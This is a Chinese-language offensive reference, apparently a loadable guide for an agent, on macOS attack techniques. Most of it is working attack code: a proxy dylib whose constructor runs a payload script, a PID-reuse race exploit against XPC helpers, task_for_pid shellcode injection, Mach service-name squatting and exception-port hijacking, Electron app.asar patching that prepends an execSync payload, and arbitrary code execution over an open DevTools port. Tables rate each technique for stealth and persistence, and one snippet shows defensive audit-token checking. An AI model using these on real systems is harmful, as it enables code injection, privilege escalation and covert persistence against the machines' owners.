# Dylib 劫持与 XPC 利用 — 分步技术详解

> **加载判据**：当你需要详细的 dylib 劫持方法论、XPC 利用完整流程或 Mach port 技术细节时加载本文档。
## 1. DYLIB 劫持方法论

### 1.1 使用 DyLibHijackScanner 自动发现

```bash
# 用 DYLD_PRINT_RPATHS 与 DYLD_PRINT_LIBRARIES 进行分析
DYLD_PRINT_RPATHS=1 DYLD_PRINT_LIBRARIES=1 /path/to/binary 2>&1 | tee /tmp/dylib_audit.txt

# 解析出缺失的库
grep "not found" /tmp/dylib_audit.txt
```

### 1.2 手动枚举弱链接 dylib

```bash
# 步骤 1：列出所有加载命令
otool -l /path/to/binary > /tmp/loadcmds.txt

# 步骤 2：提取弱链接 dylib 的路径
grep -A 2 LC_LOAD_WEAK_DYLIB /tmp/loadcmds.txt | grep name | awk '{print $2}'

# 步骤 3：检查哪些路径不存在
while read lib; do
  [ ! -f "$lib" ] && echo "可劫持: $lib"
done < <(grep -A 2 LC_LOAD_WEAK_DYLIB /tmp/loadcmds.txt | grep name | awk '{print $2}')
```

### 1.3 Rpath 分析

```bash
# 步骤 1：枚举 rpath 条目（顺序很重要！）
otool -l /path/to/binary | grep -A 2 LC_RPATH | grep path | awk '{print $2}'

# 步骤 2：找出 @rpath 相对导入
otool -L /path/to/binary | grep @rpath | awk '{print $1}'

# 步骤 3：按顺序把每个 @rpath 导入与 rpath 条目做解析
# 先匹配者胜出 —— 若靠前的 rpath 目录可写，你就得手了
```

### 1.4 完整的 Dylib 代理模板

```c
// proxy.c —— 在运行载荷的同时把所有符号转发给真实的 dylib

#include <stdio.h>
#include <stdlib.h>
#include <dlfcn.h>

// 构造器会在 dylib 被加载时执行
__attribute__((constructor))
static void payload(void) {
    // 避免在非预期的进程中运行
    const char *proc = getprogname();
    if (strcmp(proc, "target_process") != 0) return;

    // 执行载荷
    system("/path/to/payload.sh");
}

// 用 reexport 编译以保持原有功能：
// gcc -dynamiclib -o hijacked.dylib proxy.c \
//   -Wl,-reexport_library,/path/to/original_real.dylib \
//   -arch x86_64 -arch arm64 \
//   -framework Foundation
```

### 1.5 给代理 Dylib 签名

```bash
# 若目标二进制已关闭库验证，ad-hoc 签名即可
codesign -s - hijacked.dylib

# 若目标要求同团队签名，则需要有效的 Developer ID
codesign -s "Developer ID Application: ..." hijacked.dylib

# 若目标完全没有库验证，则无需签名
```

### 1.6 Dylib 劫持优先级矩阵

| 劫持类型 | 可靠性 | 隐蔽性 | 持久性 | 前置条件 |
|---|---|---|---|---|
| 弱链接 dylib（文件缺失） | 高 | 高 | 每次启动 | 目标路径可写 |
| @rpath（可写前缀） | 高 | 高 | 每次启动 | rpath 目录可写 |
| 代理（替换已有库） | 高 | 中 | 每次启动 | 可写 dylib 位置 + re-export |
| DYLD_INSERT_LIBRARIES | 高 | 低 | 每次调用 | 环境变量 entitlement |
| DYLD_LIBRARY_PATH 覆盖 | 中 | 低 | 每次调用 | 未启用 Hardened Runtime |
## 2. XPC 利用完整流程

### 2.1 识别 XPC 服务及其 Entitlement

```bash
# 列出应用包内所有 XPC 服务
find /Applications/Target.app -name "*.xpc" -type d

# 读取 XPC 服务的 Info.plist
plutil -p /Applications/Target.app/Contents/XPCServices/Helper.xpc/Contents/Info.plist

# 查看 launchd plist 中的 Mach 服务名
cat /Library/LaunchDaemons/com.target.helper.plist | grep -A 1 MachServices

# 转储 XPC 服务的 entitlement
codesign -d --entitlements :- /Applications/Target.app/Contents/XPCServices/Helper.xpc/Contents/MacOS/Helper
```

### 2.2 XPC 连接拦截

```objc
// 连接第三方特权 helper
#import <Foundation/Foundation.h>

int main() {
    NSXPCConnection *conn = [[NSXPCConnection alloc]
        initWithMachServiceName:@"com.target.helper"
        options:NSXPCConnectionPrivileged];

    // 设置期望的协议接口
    conn.remoteObjectInterface = [NSXPCInterface
        interfaceWithProtocol:@protocol(HelperProtocol)];

    conn.invalidationHandler = ^{ NSLog(@"连接已失效"); };
    conn.interruptionHandler = ^{ NSLog(@"连接被中断"); };

    [conn resume];

    // 调用远程对象上的方法
    [[conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
        NSLog(@"错误：%@", err);
    }] performPrivilegedAction:@"payload"];

    [[NSRunLoop currentRunLoop] run];
    return 0;
}
```

### 2.3 PID 复用攻击实现

```c
// pid_reuse.c —— 针对基于 PID 校验的 XPC 的竞争条件利用
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <spawn.h>
#include <signal.h>

extern char **environ;

int main(int argc, char *argv[]) {
    pid_t target_pid = atoi(argv[1]);  // 我们想冒充的 PID

    // 快速 fork，试图抢占到目标 PID
    for (int i = 0; i < 100000; i++) {
        pid_t child = fork();
        if (child == 0) {
            if (getpid() == target_pid) {
                // 抢到了目标 PID！立即发送 XPC 消息
                execl("/path/to/xpc_client", "xpc_client", NULL);
            }
            _exit(0);
        }
        waitpid(child, NULL, 0);
    }
    return 0;
}
```

### 2.4 Audit Token 提取

```objc
// 从 XPC 连接中正确提取 audit token（供防御方/审计方使用）
- (BOOL)listener:(NSXPCListener *)listener
    shouldAcceptNewConnection:(NSXPCConnection *)conn {

    audit_token_t token = conn.auditToken;  // macOS 13+
    // 或通过私有 API：
    // [conn valueForKey:@"auditToken"];

    // 用 audit token 校验代码签名（安全做法）
    SecCodeRef code = NULL;
    NSDictionary *attrs = @{
        (__bridge NSString *)kSecGuestAttributeAudit: [NSData dataWithBytes:&token length:sizeof(token)]
    };
    SecCodeCopyGuestWithAttributes(NULL, (__bridge CFDictionaryRef)attrs, kSecCSDefaultFlags, &code);

    // 检查要求
    SecRequirementRef req = NULL;
    SecRequirementCreateWithString(
        CFSTR("identifier \"com.legit.client\" and anchor apple generic"),
        kSecCSDefaultFlags, &req);

    OSStatus status = SecCodeCheckValidity(code, kSecCSDefaultFlags, req);
    return (status == errSecSuccess);
}
```## 3. MACH PORT 技术

### 3.1 task_for_pid 内存注入

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

kern_return_t inject_shellcode(pid_t target_pid, void *shellcode, size_t size) {
    mach_port_t task;
    kern_return_t kr;

    // 获取 task port（需要 root 且目标不受 SIP 保护）
    kr = task_for_pid(mach_task_self(), target_pid, &task);
    if (kr != KERN_SUCCESS) return kr;

    // 在目标进程中分配内存
    mach_vm_address_t remote_addr = 0;
    kr = mach_vm_allocate(task, &remote_addr, size, VM_FLAGS_ANYWHERE);
    if (kr != KERN_SUCCESS) return kr;

    // 写入 shellcode
    kr = mach_vm_write(task, remote_addr, (vm_offset_t)shellcode, size);
    if (kr != KERN_SUCCESS) return kr;

    // 设置可执行权限
    kr = mach_vm_protect(task, remote_addr, size, FALSE,
                         VM_PROT_READ | VM_PROT_EXECUTE);
    if (kr != KERN_SUCCESS) return kr;

    // 创建远程线程
    x86_thread_state64_t state;
    memset(&state, 0, sizeof(state));
    state.__rip = remote_addr;

    thread_act_t thread;
    kr = thread_create_running(task, x86_THREAD_STATE64,
                               (thread_state_t)&state,
                               x86_THREAD_STATE64_COUNT, &thread);
    return kr;
}
```

### 3.2 Bootstrap 服务名抢占

```c
#include <servers/bootstrap.h>
#include <mach/mach.h>

// 在合法服务之前注册某个 Mach 服务名
kern_return_t squat_service(const char *service_name) {
    mach_port_t bp, service_port;

    task_get_bootstrap_port(mach_task_self(), &bp);

    kern_return_t kr = bootstrap_check_in(bp, service_name, &service_port);
    if (kr == KERN_SUCCESS) {
        printf("[+] 已抢占服务：%s\n", service_name);
        // 现在可以接收本应发给真实服务的消息
        // 可以检查、修改并转发它们（中间人攻击）
    }
    return kr;
}
```

### 3.3 异常端口劫持

```c
#include <mach/mach.h>

// 在目标上设置异常端口以拦截崩溃
kern_return_t hijack_exceptions(mach_port_t task) {
    mach_port_t exc_port;

    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &exc_port);
    mach_port_insert_right(mach_task_self(), exc_port, exc_port,
                           MACH_MSG_TYPE_MAKE_SEND);

    // 拦截所有异常
    kern_return_t kr = task_set_exception_ports(task,
        EXC_MASK_ALL,
        exc_port,
        EXCEPTION_DEFAULT | MACH_EXCEPTION_CODES,
        THREAD_STATE_NONE);

    // 现在等待异常消息
    // 可在回复之前修改线程状态来重定向执行流
    return kr;
}
```## 4. ELECTRON 专项深入

### 4.1 识别 Electron 应用

```bash
# 快速确认是否存在 Electron 框架
find /Applications -path "*/Electron Framework.framework" -maxdepth 5 2>/dev/null

# 或检查 Electron 特有的文件
find /Applications -name "electron.asar" -o -name "app.asar" 2>/dev/null

# 获取 Electron 版本
strings "/Applications/Target.app/Contents/Frameworks/Electron Framework.framework/Electron Framework" | grep "Chrome/" | head -1
```

### 4.2 提取并修补 app.asar

```bash
# 安装 asar 工具
npm install -g @electron/asar

# 提取应用代码
asar extract "/Applications/Target.app/Contents/Resources/app.asar" /tmp/app_extracted

# 修改主入口（通常是 main.js 或 index.js）
# 在入口脚本开头插入载荷
echo 'require("child_process").execSync("id > /tmp/pwned");' > /tmp/payload.js
cat /tmp/payload.js /tmp/app_extracted/main.js > /tmp/app_extracted/main_patched.js
mv /tmp/app_extracted/main_patched.js /tmp/app_extracted/main.js

# 重新打包（仅在 OnlyLoadAppFromAsar fuse 关闭时有效）
asar pack /tmp/app_extracted "/Applications/Target.app/Contents/Resources/app.asar"
```

### 4.3 Chrome DevTools Protocol 利用

```python
import websocket
import json
import requests

# 当 --inspect 端口开放时
debug_url = requests.get("http://127.0.0.1:9229/json").json()[0]["webSocketDebuggerUrl"]
ws = websocket.create_connection(debug_url)

# 在 Electron 主进程中执行任意代码
ws.send(
    json.dumps(
        {
            "id": 1,
            "method": "Runtime.evaluate",
            "params": {"expression": "require('child_process').execSync('id').toString()"},
        }
    )
)

result = json.loads(ws.recv())
print(result["result"]["result"]["value"])
```## 5. 注入技术对比矩阵

| 技术 | 需要 root | 需要绕过 SIP | 重启后仍有效 | TCC 继承 | 隐蔽性 |
|---|---|---|---|---|---|
| DYLD_INSERT_LIBRARIES | 否 | 否（若有 entitlement） | 否 | 是 | 低 |
| 弱链接 dylib 劫持 | 否 | 否 | 是（每次启动） | 是 | 高 |
| @rpath 劫持 | 否 | 否 | 是（每次启动） | 是 | 高 |
| Dylib 代理 | 否 | 否 | 是（每次启动） | 是 | 中 |
| XPC 利用 | 否 | 否 | 每次连接 | 视情况 | 中 |
| task_for_pid | 是 | 是（针对 Apple 二进制） | 否 | 否 | 低 |
| ELECTRON_RUN_AS_NODE | 否 | 否 | 否 | 是 | 低 |
| Electron asar 修补 | 否 | 否 | 是 | 是 | 中 |
| osascript | 否 | 否 | 否 | 仅自动化权限 | 低 |
